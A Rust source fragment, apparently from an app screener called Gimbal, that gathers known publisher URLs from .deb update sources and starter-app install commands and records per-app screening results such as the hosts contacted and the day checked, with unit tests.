/// checks `.deb` updates from (gimbal-nix's `debUpdates`), and the welcome's
/// own apps' downloads and install commands.
pub fn known_publishers(index: &crate::nixindex::Index) -> Known {
    use crate::deb_update::Source as Up;
    use crate::starter_apps::{LIST, Source as St};
    let mut k = Known::default();
    for entry in index.deb_updates.values() {
        match entry.source() {
            Some(Up::Apt(a)) => k.add_url(&a.repo),
            Some(Up::GitHub(g)) => k.add_url(&format!("https://github.com/{}", g.repo)),
            Some(Up::VsCode(_)) => {
                k.add_url("https://update.code.visualstudio.com");
                k.add_url("https://packages.microsoft.com");
            }
            Some(Up::Latest(u)) | Some(Up::Fixed(u)) | Some(Up::Electron(u)) => k.add_url(&u),
            None => {}
        }
    }
    for app in LIST {
        match app.source {
            St::DebApt(repo, ..) => k.add_url(repo),
            St::DebGitHub(repo, _) | St::AppImageGitHub(repo, _) => {
                k.add_url(&format!("https://github.com/{repo}"))
            }
            St::DebLatest(u) => k.add_url(u),
            St::Command(c) => {
                for u in crate::command::parse(c).urls {
                    k.add_url(&u);
                }
            }
            _ => {}
        }
        for v in app.variants {
            for u in crate::command::parse(v.command).urls {
                k.add_url(&u);
            }
        }
    }
    k
}

#[cfg(test)]
mod known_tests {
    #[test]
    fn the_welcomes_own_apps_are_known_publishers() {
        let k = super::known_publishers(&crate::nixindex::Index::default());
        assert!(
            k.hosts
                .iter()
                .any(|(h, _)| h == "hermes-agent.nousresearch.com"),
            "{k:?}"
        );
    }
}

/// One app's result as kept (Part F1): `screened.json` beside
/// `commands.json`, keyed by `kind:id` (`deb:slack-desktop`).
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct Saved {
    pub screened: Screened,
    /// The hosts it connected to, for comparing an update (F2).
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub hosts: Vec<String>,
    /// The day it was checked, `YYYY-MM-DD`.
    pub day: String,
    #[serde(default, skip_serializing_if = "String::is_empty")]
    pub version: String,
    /// The app wasn't run in its trial (turned off, skipped or not found).
    #[serde(default, skip_serializing_if = "std::ops::Not::not")]
    pub not_tried: bool,
}

pub fn key(kind: Kind, id: &str) -> String {
    let k = match kind {
        Kind::Command | Kind::Folder => "command",
        Kind::Deb => "deb",
        Kind::AppImage => "appimage",
        Kind::Tar => "tar",
        Kind::Flake => "flake",
    };
    format!("{k}:{id}")
}

/// "Checked Dec 21: Not yet known to Gimbal" for the app's page (F1).
pub fn checked_line(saved: &Saved) -> String {
    const MONTHS: [&str; 12] = [
        "Jan", "Feb", "Mar", "Apr", "May", "Jun", "Jul", "Aug", "Sep", "Oct", "Nov", "Dec",
    ];
    let mut parts = saved.day.split('-');
    let day = match (parts.next(), parts.next(), parts.next()) {
        (Some(_), Some(m), Some(d)) => match (m.parse::<usize>(), d.parse::<u32>()) {
            (Ok(m), Ok(d)) if (1..=12).contains(&m) => format!("{} {d}", MONTHS[m - 1]),
            _ => saved.day.clone(),
        },
        _ => saved.day.clone(),
    };
    format!("Checked {day}: {}", saved.screened.label.title())
}

/// Hosts worth comparing: names (not bare addresses), each once.
pub fn hosts_of(connections: &[Connection]) -> Vec<String> {
    let mut h: Vec<String> = connections
        .iter()
        .filter(|c| !c.bare)
        .map(|c| c.host.clone())
        .collect();
    h.sort();
    h.dedup();
    h
}

#[cfg(test)]
mod saved_tests {
    use super::*;

    #[test]
    fn saved_results_read_back_and_say_their_day() {
        let s = Saved {
            screened: Screened {
                label: Label::Unknown,
                reasons: vec![],
                notes: vec![],
                known_from: None,
                matched: false,
                assistant: None,
            },
            hosts: vec!["example.com".into()],
            day: "2026-12-21".into(),
            version: "1.0".into(),
            not_tried: false,
        };
        let json = serde_json::to_string(&s).unwrap();
        assert!(json.contains("\"label\":\"unknown\""), "{json}");
        assert_eq!(serde_json::from_str::<Saved>(&json).unwrap(), s);
        assert_eq!(checked_line(&s), "Checked Dec 21: Not yet known to Gimbal");
        assert_eq!(key(Kind::Deb, "slack"), "deb:slack");
        assert_eq!(key(Kind::Folder, "pengvin"), "command:pengvin");
    }
}
